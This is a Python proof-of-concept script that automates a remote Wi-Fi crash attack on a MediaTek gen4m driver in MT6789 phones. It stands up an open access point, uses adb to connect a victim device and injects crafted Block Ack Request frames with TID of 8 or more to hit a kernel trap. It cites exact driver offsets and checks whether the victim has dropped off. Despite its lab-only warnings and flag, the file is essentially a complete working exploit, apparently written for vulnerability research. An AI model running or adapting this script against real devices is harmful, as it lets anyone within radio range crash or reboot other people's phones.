#!/usr/bin/env python3
"""
End-to-end lab-only automated PoC for the MediaTek gen4m BAR TID bug.

Target: wlan_drv_gen4m_6789.ko (build 8c1d8558...), Redmi tanzanite / MT6789.
Bug:    qmProcessBarFrame 0x64ac0 -> qmHandleRxReorderWinShift 0x64bd4
        0x64c30 cmp w9,#8 ; 0x64c34 b.hs 0x64dbc -> brk #0x5512

What this script automates:
  1. Turns an AP-capable host adapter (e.g. wlp2s0) into a local open AP on
     the chosen channel, with isolated DHCP (no internet).
  2. Optionally uses adb to enable Wi-Fi and connect a disposable victim to
     that AP via `cmd wifi connect-network`.
  3. Waits for the victim STA to associate and reads its MAC from the AP
     station table, and the AP BSSID from the AP interface.
  4. Turns the second adapter (e.g. wlan0) into monitor mode on the same
     channel, generates a 20-byte BAR with TID >= 8, and injects it.
  5. Reports whether the victim station disappears (likely panic/reboot) and
     restores the host adapters/services unless --no-restore is used.

SAFETY / AUTHORIZATION:
  * Use ONLY with a disposable victim device and an isolated local RF setup.
  * NEVER target the primary phone or an external network.
  * Requires --lab-only to make any interface/service change.
"""
import argparse
import os
import re
import secrets
import shlex
import shutil
import signal
import subprocess
import sys
import tempfile
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import bar_poc           # noqa: E402
import rnr_poc as common # noqa: E402


MAC_RE = re.compile(r"^([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}$")


def make_random_ssid():
    return "LAB-WLAN-" + secrets.token_hex(2).upper()


def read_iface_mac(iface):
    try:
        with open(f"/sys/class/net/{iface}/address") as f:
            mac = f.read().strip().lower()
        if MAC_RE.match(mac):
            return mac
    except OSError:
        pass
    # Fallback to iw dev info.
    out = common.run(["iw", "dev", iface, "info"]).stdout
    for line in out.splitlines():
        line = line.strip()
        if line.startswith("addr "):
            mac = line.split()[1].lower()
            if MAC_RE.match(mac):
                return mac
    raise SystemExit(f"[-] Could not read MAC address of {iface}")


def stop_process(proc, name):
    if not proc:
        return
    if proc.poll() is not None:
        return
    print(f"[*] Stopping {name} (pid {proc.pid})...", flush=True)
    try:
        proc.terminate()
        proc.wait(timeout=3)
    except subprocess.TimeoutExpired:
        proc.kill()
        try:
            proc.wait(timeout=2)
        except subprocess.TimeoutExpired:
            pass
    except Exception:
        pass


def write_hostapd_config(path, iface, ssid, channel, bssid, ctrl_dir,
                         ap_ht=0, ap_wmm=0):
    # Open network, no internet, 2.4 GHz.  HT/WMM are explicit so the
    # firmware-gating matrix (11g vs 11n, WMM off/on) can be reproduced.
    text = f"""interface={iface}
driver=nl80211
ssid={ssid}
hw_mode=g
channel={channel}
ieee80211n={int(bool(ap_ht))}
auth_algs=1
wmm_enabled={int(bool(ap_wmm))}
ignore_broadcast_ssid=0
ctrl_interface={ctrl_dir}
ctrl_interface_group=0
"""
    with open(path, "w") as f:
        f.write(text)


def configure_ap_interface(ap_iface, channel):
    if have_or_die("hostapd") is None:
        raise SystemExit("[-] hostapd is required for automatic AP mode.")
    if not common.have("iw"):
        raise SystemExit("[-] 'iw' is required.")

    if common.have("nmcli"):
        common.run(["nmcli", "device", "disconnect", ap_iface])
        common.run(["nmcli", "device", "set", ap_iface, "managed", "no"])

    r = common.run(["ip", "link", "set", ap_iface, "down"])
    if r.returncode != 0:
        raise SystemExit(f"[-] Failed to bring {ap_iface} down: {r.stderr.strip()}")

    # iwlwifi/mac80211 use __ap; some other drivers accept "ap".
    # Reset to managed while down and let hostapd perform the AP mode switch
    # itself. Pre-setting type __ap and bringing the interface up before
    # hostapd can cause iwlwifi/nl80211 to report:
    #   "Match already configured" / "Could not configure driver mode".
    r = common.run(["iw", "dev", ap_iface, "set", "type", "managed"])
    if r.returncode != 0:
        print(f"[!] Note: could not reset {ap_iface} to managed before AP "
              f"start: {r.stderr.strip()}", flush=True)

    common.run(["ip", "addr", "flush", "dev", ap_iface])
    common.run(["ip", "addr", "add", "192.0.2.1/24", "dev", ap_iface])
    # Leave the interface down; hostapd sets AP type, configures the channel,
    # and brings the interface up during initialization.


def have_or_die(prog):
    path = common.have(prog)
    if not path:
        return None
    return path


def start_hostapd(ap_iface, conf_path, log_path):
    if not common.have("hostapd"):
        raise SystemExit("[-] hostapd is not installed.")
    hostapd_bin = shutil.which("hostapd") or "/usr/sbin/hostapd"
    log = open(log_path, "w")
    proc = subprocess.Popen(
        [hostapd_bin, conf_path],
        stdout=log, stderr=subprocess.STDOUT, text=True)
    time.sleep(1.5)
    if proc.poll() is not None:
        log.close()
        tail = ""
        try:
            with open(log_path, errors="ignore") as f:
                tail = "".join(f.readlines()[-30:])
        except OSError:
            pass
        raise RuntimeError(
            f"hostapd exited early (rc={proc.returncode}).\n{tail}")
    return proc, log


def wait_hostapd_ready(ap_iface, ctrl_dir, proc, timeout=10.0):
    deadline = time.time() + timeout
    while time.time() < deadline:
        if proc.poll() is not None:
            raise SystemExit(f"[-] hostapd exited (rc={proc.returncode}).")
        if common.have("hostapd_cli"):
            hostapd_cli_bin = (shutil.which("hostapd_cli") or
                               "/usr/sbin/hostapd_cli")
            r = common.run([hostapd_cli_bin, "-p", ctrl_dir, "-i", ap_iface,
                            "status"])
            if "state=ENABLED" in r.stdout:
                return
        else:
            time.sleep(0.3)
            return
        time.sleep(0.25)
    print("[!] Warning: did not observe hostapd state=ENABLED; continuing.",
          flush=True)


def start_dnsmasq(ap_iface, log_path, lease_file):
    if not common.have("dnsmasq"):
        print("[!] dnsmasq not found; victim may remain at 'Obtaining IP'.",
              flush=True)
        return None, None
    dnsmasq_bin = shutil.which("dnsmasq") or "/usr/sbin/dnsmasq"
    log = open(log_path, "w")
    cmd = [
        dnsmasq_bin, "--no-daemon", "--conf-file=/dev/null", "--no-resolv",
        "--no-hosts", "--port=0",
        f"--interface={ap_iface}", "--bind-interfaces",
        "--dhcp-range=192.0.2.10,192.0.2.50,12h",
        "--dhcp-option=3,192.0.2.1",
        f"--dhcp-leasefile={lease_file}",
    ]
    proc = subprocess.Popen(cmd, stdout=log, stderr=subprocess.STDOUT, text=True)
    time.sleep(0.5)
    if proc.poll() is not None:
        log.close()
        print("[!] Warning: dnsmasq exited early; continuing without DHCP.",
              flush=True)
        return None, None
    return proc, log


def adb_base(adb_bin, serial):
    base = [adb_bin]
    if serial and serial != "auto":
        base += ["-s", serial]
    return base


def adb_shell(adb_bin, serial, args, su_fallback=False):
    base = adb_base(adb_bin, serial)
    cmd = base + ["shell"] + args
    try:
        r = subprocess.run(cmd, text=True, capture_output=True)
    except FileNotFoundError:
        return 127, "", "adb not found"
    if r.returncode == 0 or not su_fallback:
        return r.returncode, r.stdout, r.stderr
    # Fallback via su -c for rooted disposable devices.
    shell_str = " ".join(shlex.quote(a) for a in args)
    cmd2 = base + ["shell", "su", "-c", shell_str]
    r2 = subprocess.run(cmd2, text=True, capture_output=True)
    return r2.returncode, r2.stdout, r2.stderr


def auto_connect_victim(adb_bin, serial, ssid, bssid):
    print("[*] Enabling Wi-Fi and requesting victim connection via adb...",
          flush=True)
    rc, out, err = adb_shell(adb_bin, serial,
                             ["cmd", "wifi", "set-wifi-enabled", "enabled"],
                             su_fallback=True)
    print(f"[adb] set-wifi-enabled rc={rc} {(out or err).strip()}",
          flush=True)
    rc, out, err = adb_shell(adb_bin, serial, ["svc", "wifi", "enable"])
    print(f"[adb] svc wifi enable rc={rc} {(out or err).strip()}", flush=True)
    adb_shell(adb_bin, serial, ["input", "keyevent", "KEYCODE_WAKEUP"])
    time.sleep(1.5)
    adb_shell(adb_bin, serial, ["cmd", "wifi", "start-scan"])

    args = ["cmd", "wifi", "connect-network", ssid, "open", "-b", bssid]
    rc, out, err = adb_shell(adb_bin, serial, args, su_fallback=True)
    msg = (out or err or "").strip().replace("\n", " ")
    print(f"[adb] connect-network rc={rc} {msg}", flush=True)
    if rc != 0:
        print("[!] Automatic victim connect failed. Connect manually to SSID "
              f"'{ssid}' on the disposable victim.", flush=True)


def wait_for_station(ap_iface, wanted_mac, timeout):
    print(f"[*] Waiting up to {timeout:.0f}s for a station on {ap_iface}...",
          flush=True)
    deadline = time.time() + timeout
    last_print = 0.0
    while time.time() < deadline:
        stations = bar_poc.get_ap_stations(ap_iface)
        if wanted_mac:
            stations = [s for s in stations if s == wanted_mac]
        if stations:
            if len(stations) > 1:
                print(f"[!] Multiple stations associated: {stations}; "
                      f"selecting {stations[0]}.", flush=True)
            return stations[0]
        now = time.time()
        if now - last_print >= 5.0:
            print(f"[*] Still waiting for association on {ap_iface}...",
                  flush=True)
            last_print = now
        time.sleep(0.5)
    return None


def send_payload_count(iface, pcap_path, count, inter):
    try:
        from scapy.all import rdpcap, sendp
    except ImportError as e:
        raise SystemExit(f"[-] scapy is required: {e}")
    pkts = rdpcap(pcap_path)
    if not pkts:
        raise SystemExit(f"[-] Empty payload pcap: {pcap_path}")
    for _ in range(max(1, count)):
        sendp(pkts, iface=iface, inter=inter, verbose=False)
    print(f"[+] Payload 1 sent: {max(1, count)} x {len(pkts)} frame(s) "
          f"from {os.path.basename(pcap_path)}", flush=True)


def send_payload_duration(iface, pcap_path, duration, inter):
    try:
        from scapy.all import rdpcap, sendp
    except ImportError as e:
        raise SystemExit(f"[-] scapy is required: {e}")
    pkts = rdpcap(pcap_path)
    if not pkts:
        raise SystemExit(f"[-] Empty payload pcap: {pcap_path}")
    start = time.monotonic()
    frames = 0
    batches = 0
    print(f"[*] Sending payload 2 from {os.path.basename(pcap_path)} "
          f"for {duration:.1f}s...", flush=True)
    while time.monotonic() - start < duration:
        sendp(pkts, iface=iface, inter=inter, verbose=False)
        batches += 1
        frames += len(pkts)
    elapsed = time.monotonic() - start
    print(f"[+] Payload 2 done: {batches} batch(es), {frames} frame(s) in "
          f"{elapsed:.2f}s", flush=True)


def start_ap_with_fallback(ap_iface, conf_path, log_path, ctrl_dir):
    """Start hostapd; retry once with explicit __ap/down if needed."""
    try:
        proc, logf = start_hostapd(ap_iface, conf_path, log_path)
        wait_hostapd_ready(ap_iface, ctrl_dir, proc)
        return proc, logf
    except RuntimeError as e:
        print("[!] hostapd first attempt failed:")
        print(str(e))
        print("[*] Retrying hostapd with interface explicitly set to __ap "
              "while down...", flush=True)
        common.run(["ip", "link", "set", ap_iface, "down"])
        r = common.run(["iw", "dev", ap_iface, "set", "type", "__ap"])
        if r.returncode != 0:
            r = common.run(["iw", "dev", ap_iface, "set", "type", "ap"])
            if r.returncode != 0:
                raise SystemExit("[-] Could not set AP mode on retry.")
        proc, logf = start_hostapd(ap_iface, conf_path, log_path)
        wait_hostapd_ready(ap_iface, ctrl_dir, proc)
        return proc, logf


def main():
    ap = argparse.ArgumentParser(
        description="One-command isolated-lab PoC for the gen4m BAR TID>=8 "
                    "UBSAN trap")
    ap.add_argument("--lab-only", action="store_true",
                    help="REQUIRED acknowledgement that this is an isolated "
                         "lab with a disposable victim")
    ap.add_argument("--list-interfaces", action="store_true",
                    help="list wireless interfaces and exit")
    ap.add_argument("--ap-iface", default="wlp2s0",
                    help="AP-capable host interface for the local lab AP")
    ap.add_argument("--inject-iface", default="wlan0",
                    help="monitor/injection interface")
    ap.add_argument("--channel", type=lambda x: int(x, 0), default=6,
                    help="channel (default: 6)")
    ap.add_argument("--ap-ht", type=int, choices=(0, 1), default=0,
                    help="enable 802.11n/HT in the lab AP (0/1, default: 0)")
    ap.add_argument("--ap-wmm", type=int, choices=(0, 1), default=0,
                    help="enable WMM in the lab AP (0/1, default: 0)")
    ap.add_argument("--ssid", default=None,
                    help="AP SSID (default: random LAB-WLAN-XXXX)")
    ap.add_argument("--tid", type=lambda x: int(x, 0), default=8,
                    help="default BAR TID for both payloads (default: 8)")
    ap.add_argument("--payload1-tid", type=lambda x: int(x, 0), default=None,
                    help="TID for payload 1 (default: same as --tid)")
    ap.add_argument("--payload2-tid", type=lambda x: int(x, 0), default=None,
                    help="TID for payload 2 (default: same as --tid)")
    ap.add_argument("--payload1-count", type=int, default=1,
                    help="how many times to send the payload 1 pcap (default: 1)")
    ap.add_argument("--between-delay", type=float, default=10.0,
                    help="seconds to sleep between payload 1 and payload 2 "
                         "(default: 10)")
    ap.add_argument("--payload2-duration", type=float, default=5.0,
                    help="seconds to continuously send payload 2 (default: 5)")
    ap.add_argument("--ssn", type=lambda x: int(x, 0), default=0,
                    help="BAR starting sequence number (default: 0)")
    ap.add_argument("--repeat", type=int, default=100,
                    help="frames per payload 2 pcap batch (default: 100)")
    ap.add_argument("--inter", type=float, default=0.005,
                    help="delay between BAR frames in seconds")
    ap.add_argument("--assoc-timeout", type=float, default=60.0,
                    help="seconds to wait for victim association")
    ap.add_argument("--settle", type=float, default=2.0,
                    help="seconds to wait after association before injection")
    ap.add_argument("--station-mac", default=None,
                    help="optional expected victim STA MAC")
    ap.add_argument("--adb", default="adb",
                    help="adb executable (default: adb)")
    ap.add_argument("--victim-serial", default=None,
                    help="disposable victim adb serial (or 'auto' if only one "
                         "device is connected); enables automatic "
                         "'cmd wifi connect-network'")
    ap.add_argument("--out", default=None,
                    help="optional prefix/path for generated payload 1 pcap")
    ap.add_argument("--unblock-rfkill", action="store_true",
                    help="run 'rfkill unblock wifi' before configuring")
    ap.add_argument("--no-restore", action="store_true",
                    help="do not stop services/restore adapters on exit")
    ap.add_argument("--dry-run", action="store_true",
                    help="print the planned AP/association/payload sequence "
                         "and exit without touching interfaces")
    args = ap.parse_args()

    print("=" * 74)
    print("MediaTek gen4m BAR TID bounds auto-PoC (lab-only)")
    print("Target: qmHandleRxReorderWinShift @ 0x64bd4 -> brk #0x5512")
    print("=" * 74)

    if args.list_interfaces:
        ifaces = common.list_wireless_interfaces()
        print("Wireless interfaces:", ", ".join(ifaces) if ifaces else "(none)")
        return 0

    if args.ap_iface == args.inject_iface:
        print("[-] --ap-iface and --inject-iface must differ.", file=sys.stderr)
        return 2
    p1_tid = args.tid if args.payload1_tid is None else args.payload1_tid
    p2_tid = args.tid if args.payload2_tid is None else args.payload2_tid
    if not (0 <= p1_tid <= 15 and 0 <= p2_tid <= 15):
        print("[-] BAR TIDs must be in 0..15.", file=sys.stderr)
        return 2
    if args.between_delay < 0 or args.payload2_duration < 0:
        print("[-] Delays/durations must be non-negative.", file=sys.stderr)
        return 2

    ssid = args.ssid if args.ssid else make_random_ssid()
    if len(ssid) > 32:
        print("[-] SSID must be <= 32 bytes.", file=sys.stderr)
        return 2

    root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    gen_dir = os.path.join(root, "pcaps", "generated")
    os.makedirs(gen_dir, exist_ok=True)
    payload1_path = os.path.join(gen_dir,
                                 f"bar_auto_payload1_tid{p1_tid}.pcap")
    payload2_path = os.path.join(gen_dir,
                                 f"bar_auto_payload2_tid{p2_tid}.pcap")
    if args.out:
        payload1_path = args.out
        base, ext = os.path.splitext(args.out)
        payload2_path = base + f"_payload2{ext or '.pcap'}"

    if args.dry_run:
        print("[DRY RUN] No interface or service was modified.")
        print(f"  AP interface:     {args.ap_iface}")
        print(f"  Inject interface: {args.inject_iface}")
        print(f"  Channel:          {args.channel}")
        print(f"  AP HT (11n):      {args.ap_ht}")
        print(f"  AP WMM:           {args.ap_wmm}")
        print(f"  SSID:             {ssid}")
        print(f"  Payload 1:        TID {p1_tid}, count {args.payload1_count}, "
              f"pcap {payload1_path}")
        print(f"  Between delay:    {args.between_delay:.1f}s")
        print(f"  Payload 2:        TID {p2_tid}, duration "
              f"{args.payload2_duration:.1f}s, pcap {payload2_path}")
        print(f"  Victim serial:    {args.victim_serial or '(manual connect)'}")
        print("[DRY RUN] BAR pcap generation/validation: skipped (needs RA/TA "
              "from live association).")
        return 0

    if not args.lab_only:
        print("[!] Refusing to configure AP/inject without --lab-only.\n"
              "    Use only with a disposable victim and isolated RF lab.\n"
              "    Never run against the primary phone or external networks.",
              file=sys.stderr)
        return 2

    if os.geteuid() != 0:
        print("[-] Root is required to configure AP/monitor interfaces.",
              file=sys.stderr)
        return 2

    # Validate target BAR arithmetic model before changing interfaces.
    for tid in (p1_tid, p2_tid):
        test_frame = bar_poc.build_bar_frame(
            "02:00:00:00:00:01", "02:00:00:00:00:02", tid, args.ssn)
        assert len(test_frame) == 20

    tmpdir = tempfile.mkdtemp(prefix="bar_auto_")
    ctrl_dir = os.path.join(tmpdir, "hostapd_ctrl")
    os.makedirs(ctrl_dir, exist_ok=True)
    ap_conf = os.path.join(tmpdir, "hostapd.conf")
    hostapd_log_path = os.path.join(gen_dir, "bar_auto_hostapd.log")
    dnsmasq_log_path = os.path.join(gen_dir, "bar_auto_dnsmasq.log")

    hostapd_proc = dnsmasq_proc = None
    hostapd_log_f = dnsmasq_log_f = None
    inject_configured = False
    ap_configured = False

    try:
        ap_bssid = read_iface_mac(args.ap_iface)
        print(f"[*] AP interface {args.ap_iface} BSSID will be {ap_bssid}")
        print(f"[*] SSID: {ssid}  channel: {args.channel}")

        configure_ap_interface(args.ap_iface, args.channel)
        ap_configured = True
        write_hostapd_config(ap_conf, args.ap_iface, ssid, args.channel,
                             ap_bssid, ctrl_dir, ap_ht=args.ap_ht,
                             ap_wmm=args.ap_wmm)
        hostapd_proc, hostapd_log_f = start_ap_with_fallback(
            args.ap_iface, ap_conf, hostapd_log_path, ctrl_dir)

        dnsmasq_lease = os.path.join(tmpdir, "dnsmasq.leases")
        dnsmasq_proc, dnsmasq_log_f = start_dnsmasq(
            args.ap_iface, dnsmasq_log_path, dnsmasq_lease)

        if args.victim_serial:
            auto_connect_victim(args.adb, args.victim_serial, ssid, ap_bssid)
        else:
            print(f"[*] Connect the disposable victim to open SSID '{ssid}' "
                  f"on channel {args.channel} now.", flush=True)

        wanted = (bar_poc.normalize_mac(args.station_mac, "station MAC")
                  if args.station_mac else None)
        sta_mac = wait_for_station(args.ap_iface, wanted, args.assoc_timeout)
        if not sta_mac:
            raise SystemExit(
                "[-] No associated victim station appeared before timeout.\n"
                f"    Verify the victim joined SSID '{ssid}', or use --victim-serial "
                f"with adb to auto-connect.")

        print(f"[+] Victim associated: STA={sta_mac}  AP BSSID={ap_bssid}")
        if args.settle > 0:
            print(f"[*] Waiting {args.settle:.1f}s for STA_REC/WTBL state to "
                  f"settle...", flush=True)
            time.sleep(args.settle)

        # Configure the injection radio only after association exists.
        print(f"[*] Configuring injection interface {args.inject_iface} into "
              f"monitor mode on channel {args.channel}...")
        common.check_monitor_support(args.inject_iface)
        common.configure_interface(args.inject_iface, args.channel,
                                   unblock_rfkill=args.unblock_rfkill)
        inject_configured = True

        print(f"[*] BAR target: RA={sta_mac} TA={ap_bssid} SSN={args.ssn}")
        if p1_tid >= 8 or p2_tid >= 8:
            print("[!] Trigger mode: TID >= 8 should execute brk #0x5512 in "
                  "qmHandleRxReorderWinShift.", flush=True)

        bar_poc.write_bar_pcap(payload1_path, args.channel, sta_mac, ap_bssid,
                               p1_tid, args.ssn, 1)
        print(f"[*] Phase 1: payload 1 TID={p1_tid}, "
              f"count={args.payload1_count}", flush=True)
        send_payload_count(args.inject_iface, payload1_path,
                           args.payload1_count, args.inter)

        print(f"[*] Sleeping {args.between_delay:.1f}s before payload 2...",
              flush=True)
        time.sleep(args.between_delay)

        remaining_mid = bar_poc.get_ap_stations(args.ap_iface)
        if sta_mac not in remaining_mid:
            print(f"[!] Victim STA {sta_mac} is no longer associated after "
                  f"payload 1 (possible crash/reboot). Sending payload 2 as "
                  f"requested anyway.", flush=True)

        bar_poc.write_bar_pcap(payload2_path, args.channel, sta_mac, ap_bssid,
                               p2_tid, args.ssn, args.repeat)
        print(f"[*] Phase 2: payload 2 TID={p2_tid} for "
              f"{args.payload2_duration:.1f}s", flush=True)
        send_payload_duration(args.inject_iface, payload2_path,
                              args.payload2_duration, args.inter)
        print("[+] PoC sequence complete.", flush=True)

        remaining = bar_poc.get_ap_stations(args.ap_iface)
        if sta_mac in remaining:
            print(f"[*] Victim STA {sta_mac} is still associated after the "
                  f"sequence.")
            if p1_tid >= 8 or p2_tid >= 8:
                print("    The trigger may not have landed; check victim dmesg "
                      "and ensure the BAR was sent on the same channel.")
        else:
            print(f"[+] Victim STA {sta_mac} is no longer associated. This may "
                  f"indicate a kernel panic/reboot.")
            print("    Pull /sys/fs/pstore/console-ramoops* before another "
                  "reboot to capture the BRK trace.")
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user.", flush=True)
    finally:
        # Stop daemons first while the AP interface still exists.
        stop_process(dnsmasq_proc, "dnsmasq")
        stop_process(hostapd_proc, "hostapd")
        for f in (hostapd_log_f, dnsmasq_log_f):
            try:
                if f:
                    f.close()
            except Exception:
                pass

        if not args.no_restore:
            if ap_configured:
                common.run(["ip", "addr", "flush", "dev", args.ap_iface])
                common.restore_interface(args.ap_iface)
            if inject_configured:
                common.restore_interface(args.inject_iface)
        else:
            print(f"[*] --no-restore: leaving hostapd log at {hostapd_log_path} "
                  f"and interfaces configured.")
        try:
            if os.path.isdir(ctrl_dir) and not os.listdir(ctrl_dir):
                os.rmdir(ctrl_dir)
            os.rmdir(tmpdir)
        except OSError:
            pass

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
